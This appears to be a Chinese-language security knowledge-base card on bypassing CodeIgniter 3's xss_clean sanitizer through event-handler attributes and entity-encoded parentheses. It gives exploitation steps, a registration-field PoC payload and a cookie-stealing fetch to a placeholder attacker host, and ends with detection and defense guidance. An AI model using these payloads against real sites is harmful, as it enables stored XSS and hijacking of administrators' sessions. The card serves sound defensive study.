---
id: web-generic-xss-codeigniter-xss-clean-event-handler-entity-bypass
title: CodeIgniter xss_clean 消毒盲点：onclick 等事件处理器不在关键字表，括号实体化后 HTML 解码仍执行，引号闭合即可注入存储型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: codeigniter-xss-clean-event-handler-entity-bypass
tags:
- php
- xss
- stored-xss
- sanitizer-bypass
- codeigniter
- event-handler
- entity-encoding
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1230
  verified_at: '2026-12-14T07:44:31+08:00'
  notes: 已对照原文全文与12张图核对；注册用户名引号闭合注入 onclick、实体化后仍执行、后台用户列表未编码输出与 image04-06 一致；原文为迅睿CMS基于CodeIgniter4移植的CI3风格xss_clean，卡内表述准确；UA存储型XSS仅自伤且后台已转义，跳过合理；未本地复现
url: /docs/web/generic/xss/web-generic-xss-codeigniter-xss-clean-event-handler-entity-bypass/
draft: false
kb_aliases:
- xss_clean 绕过
- CodeIgniter 3 XSS 过滤绕过
- onclick 实体括号执行
- xss_clean 事件处理器盲区
- Phpcmf xss_clean
---

## 一句话结论

CodeIgniter 3 风格的 `xss_clean` 只把“关键字+括号”做 HTML 实体化、且关键字列表里没有任何事件处理器名（onclick/onmouseover 等），反引号过滤分支又要求关键字后紧跟反引号；因此 `" onclick="alert(1)"` 这类载荷经 `xss_clean` 后仅变成 `" onclick="alert&#40;1&#41;"`——浏览器解析属性值时先做 HTML 实体解码再交给 JS 引擎，点击即执行，配合后台输出未做编码即构成存储型 XSS。

## 原理

- `xss_clean`（CI3 及其 fork，如 Phpcmf/迅睿系 CMS）的处理链：remove_invisible_characters → URL 解码 → 属性值实体转换 → `_do_never_allowed` → 空白压缩（compact_exploded_words）→ 标签黑名单（`<a`/`<img`/`script|xss`）→ naughty HTML 实体化 → 关键字括号实体化 → 反引号关键字实体化。
- 盲点一：关键字表只有 `alert|prompt|confirm|cmd|passthru|eval|exec|expression|system|fopen|fsockopen|file|file_get_contents|readfile|unlink`，**不含 onclick/onmouseover 等事件处理器名**——事件处理器本身不会被识别或删除。
- 盲点二：括号实体化 `alert(1)` → `alert&#40;1&#41;` 只在“文本节点”上下文有效；当载荷位于 HTML 属性值（如 `onclick="..."`）中时，HTML 解析器会先把属性值里的实体解码回 `alert(1)`，再作为 JS 执行，实体化形同虚设。
- 盲点三：反引号分支的正则要求关键字后紧跟反引号（``alert`1` `` 会被处理），普通函数调用 `alert(1)` 不走该分支，属实现层面的设计缺陷。
- `compact_exploded_words` 只是把关键字内部的空白（`a l e r t`）压缩回 `alert`，是规范化而非拦截。
- 攻击链：注册字段（如用户名）提交 `" onclick="alert(1)"` → `xss_clean` 仅实体化括号 → 原样入库 → 后台用户列表把用户名输出进 HTML 属性且未 `htmlspecialchars` → 双引号闭合原属性、注入新 `onclick` 属性 → 管理员点击该用户条目时执行。
- 为什么成立：消毒器按“关键字黑名单+实体化”设计，但 XSS 的本质是上下文问题——输出点位于属性/事件处理器上下文时，实体编码不会阻止 JS 执行；消毒器与输出上下文双重失配。

## 触发条件

- 输入流经 CI3 `xss_clean`（或基于其改造的框架函数）后入库，应用误以为已消毒。
- 存在把该数据输出到 HTML 属性上下文的页面（用户列表的 title/onclick、链接属性等），且输出未再做 `htmlspecialchars`。
- 存储型场景要求受害者（如管理员）会浏览该页面并有点击/悬停交互（onclick 需点击，onmouseover 可悬停触发）。

## 利用步骤

1. 确认输入经过 `xss_clean` 且输出未编码：注册一个用户名 `" onclick="alert(1)"`。
2. 在后台用户列表找到该用户，查看页面源码确认载荷已被实体化为 `" onclick="alert&#40;1&#41;"`。
3. 点击该用户条目触发弹窗（原文实测在后台用户列表点击时执行）。
4. 换成 `" onmouseover="alert(1)"`（悬停即触发）或 `" onclick="fetch('//attacker/'+document.cookie)"`（会话窃取）提高成功率。

## PoC

注册请求字段：

```text
账号: " onclick="alert(1)"
密码: test
```

经 `xss_clean` 后入库的值（括号被实体化）：

```text
" onclick="alert&#40;1&#41;"
```

后台渲染为（引号闭合原属性 + 注入事件属性）：

```html
<a href="..." title="" onclick="alert&#40;1&#41;">用户名</a>
<!-- 浏览器解码后等价于 onclick="alert(1)"，点击执行 -->
```

## 变体与关联

- 关联：[[web-generic-xss-admin-blind-stored-registration]]（注册→后台列表未编码，属“完全无过滤”版本；本卡是其“消毒器可被绕过”版本，两者互补）。
- 关联：[[web-generic-xss-apos-entity-attribute-js-breakout]]（实体编码在属性内 JS 字符串上下文的同类盲区）。
- 变体：关键字表内的函数（alert/eval/system 等）可改用 `onerror`/`onmouseover` 等事件属性或 `location=javascript:...` 等非函数调用形式绕过；标签被拦时可用属性闭合 + 事件属性（无需尖括号）。
- 边界：输出点若在标签文本节点而非属性内，onclick 不生效、需构造标签；若输出经 `htmlspecialchars(ENT_QUOTES)` 则本手法失效；CI4 已移除 `xss_clean`，改用 `esc()` 输出编码。

## 检测与防御

- 防御：不要依赖 `xss_clean` 之类输入侧黑名单；在输出点按上下文编码（HTML 属性用 `htmlspecialchars($v, ENT_QUOTES)`，JS 上下文用 JSON 编码）；用户名等字段做字符白名单。
- 检测：注册/资料字段出现引号 + `on*=` 事件属性、实体化后的 `&#40;`/`&#41;`；后台用户列表页面源码出现未编码的用户输入；WAF 关注 `" onclick=`、`" onmouseover=` 等属性闭合模式。
- 加固：CSP 限制内联事件处理器（`script-src` 无 `unsafe-inline`）；升级到提供输出编码 API 的框架版本。
